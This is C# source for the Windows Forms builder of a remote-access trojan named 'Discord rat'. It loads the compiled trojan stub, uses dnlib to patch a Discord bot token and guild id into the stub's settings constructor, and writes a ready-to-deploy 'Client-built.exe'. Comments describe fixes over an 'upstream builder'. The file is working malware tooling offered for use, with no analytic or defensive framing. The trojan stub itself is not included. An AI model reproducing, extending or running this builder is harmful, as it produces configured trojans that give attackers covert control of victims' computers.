using dnlib.DotNet;
using dnlib.DotNet.Emit;
using System;
using System.Collections.Generic;
using System.Drawing;
using System.IO;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace builder
{
    /// <summary>
    /// Builds a client payload: loads the compiled stub, rewrites the two settings literals
    /// and writes <c>Client-built.exe</c> beside the builder.
    /// </summary>
    internal partial class Form1 : Form
    {
        private const string StubName = "Discord rat.exe";
        private const string OutputName = "Client-built.exe";
        private const string SettingsType = "Discord_rat.settings";

        /// <summary>Frame colour around the two text boxes; the controls carry no border of their own.</summary>
        private static readonly Color BorderColor = Color.FromArgb(43, 43, 54);

        private bool building;

        public Form1()
        {
            InitializeComponent();
            // A channel snowflake is at most 20 digits; the token stays short enough to stay visible.
            textBox1.MaxLength = 200;
            textBox2.MaxLength = 20;
        }

        /// <summary>
        /// Draws the 1px frame around each text box. The controls use
        /// <see cref="BorderStyle.None"/> because a fixed border paints a system colour.
        /// </summary>
        protected override void OnPaint(PaintEventArgs e)
        {
            base.OnPaint(e);
            using (Pen pen = new Pen(BorderColor))
            {
                Outline(e.Graphics, pen, textBox1);
                Outline(e.Graphics, pen, textBox2);
            }
        }

        /// <summary>Strokes a rectangle one pixel outside the control bounds.</summary>
        private static void Outline(Graphics graphics, Pen pen, Control control)
        {
            graphics.DrawRectangle(pen, control.Left - 1, control.Top - 1, control.Width + 1, control.Height + 1);
        }

        /// <summary>Validates the two fields, patches the stub and writes the payload.</summary>
        private async void button1_Click(object sender, EventArgs e)
        {
            if (building)
            {
                return;
            }
            string token = textBox1.Text.Trim();
            string guild = textBox2.Text.Trim();
            if (token.Length < 20)
            {
                DarkDialog.Show(this, "Build failed", "Bot token is missing or too short.");
                return;
            }
            if (guild.Length < 18 || guild.Length > 20)
            {
                DarkDialog.Show(this, "Build failed", "Guild id must be 18-20 digits.");
                return;
            }
            string stub = ResolveStub();
            if (stub == null)
            {
                DarkDialog.Show(
                    this,
                    "Build failed",
                    "Payload stub not found. Build the payload project so that " + StubName + " sits in a Release folder next to the builder.");
                return;
            }

            string outPath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, OutputName);
            SetBuilding(true);
            try
            {
                await Task.Run(delegate { Patch(stub, outPath, token, guild); });
                DarkDialog.Show(this, "Build complete", "Written to:\n" + outPath);
            }
            catch (Exception error)
            {
                DarkDialog.Show(this, "Build failed", error.Message);
            }
            finally
            {
                SetBuilding(false);
            }
        }

        /// <summary>Locks the form while the patch runs on a worker thread.</summary>
        private void SetBuilding(bool active)
        {
            building = active;
            button1.Enabled = !active;
            button1.Text = active ? "Building" : "Build";
            textBox1.ReadOnly = active;
            textBox2.ReadOnly = active;
        }

        /// <summary>
        /// Finds the compiled stub. The upstream builder only looked at
        /// <c>CurrentDirectory\Release</c>, which misses a normal Release build.
        /// </summary>
        private static string ResolveStub()
        {
            string baseDir = AppDomain.CurrentDomain.BaseDirectory;
            string[] candidates =
            {
                Path.Combine(baseDir, "Release", StubName),
                Path.Combine(baseDir, StubName),
                Path.Combine(Environment.CurrentDirectory, "Release", StubName),
                Path.Combine(Environment.CurrentDirectory, StubName),
                Path.GetFullPath(Path.Combine(baseDir, @"..\..\..\..\Discord rat\bin\Release", StubName))
            };
            foreach (string candidate in candidates)
            {
                if (File.Exists(candidate))
                {
                    return candidate;
                }
            }
            return null;
        }

        /// <summary>
        /// Rewrites the two <c>ldstr</c> operands in <c>settings</c>. Setting them by index
        /// breaks if the compiler ever reorders the field initialisers, so the literals are
        /// located by opcode instead.
        /// </summary>
        private static void Patch(string stub, string outPath, string token, string guild)
        {
            AssemblyDef assembly = AssemblyDef.Load(stub);
            TypeDef settings = FindSettingsType(assembly);
            if (settings == null)
            {
                throw new InvalidOperationException("Stub has no " + SettingsType + " type.");
            }
            MethodDef initializer = settings.FindMethod(".cctor");
            if (initializer == null || initializer.Body == null)
            {
                throw new InvalidOperationException("Stub settings type has no static constructor.");
            }
            List<Instruction> literals = new List<Instruction>();
            foreach (Instruction instruction in initializer.Body.Instructions)
            {
                if (instruction.OpCode == OpCodes.Ldstr)
                {
                    literals.Add(instruction);
                }
            }
            if (literals.Count < 2)
            {
                throw new InvalidOperationException("Stub settings type does not hold two string literals.");
            }
            literals[0].Operand = token;
            literals[1].Operand = guild;
            assembly.Write(outPath);
        }

        /// <summary>The single module that carries the settings type.</summary>
        private static TypeDef FindSettingsType(AssemblyDef assembly)
        {
            foreach (ModuleDef module in assembly.Modules)
            {
                foreach (TypeDef type in module.GetTypes())
                {
                    if (type.FullName == SettingsType)
                    {
                        return type;
                    }
                }
            }
            return null;
        }
    }
}
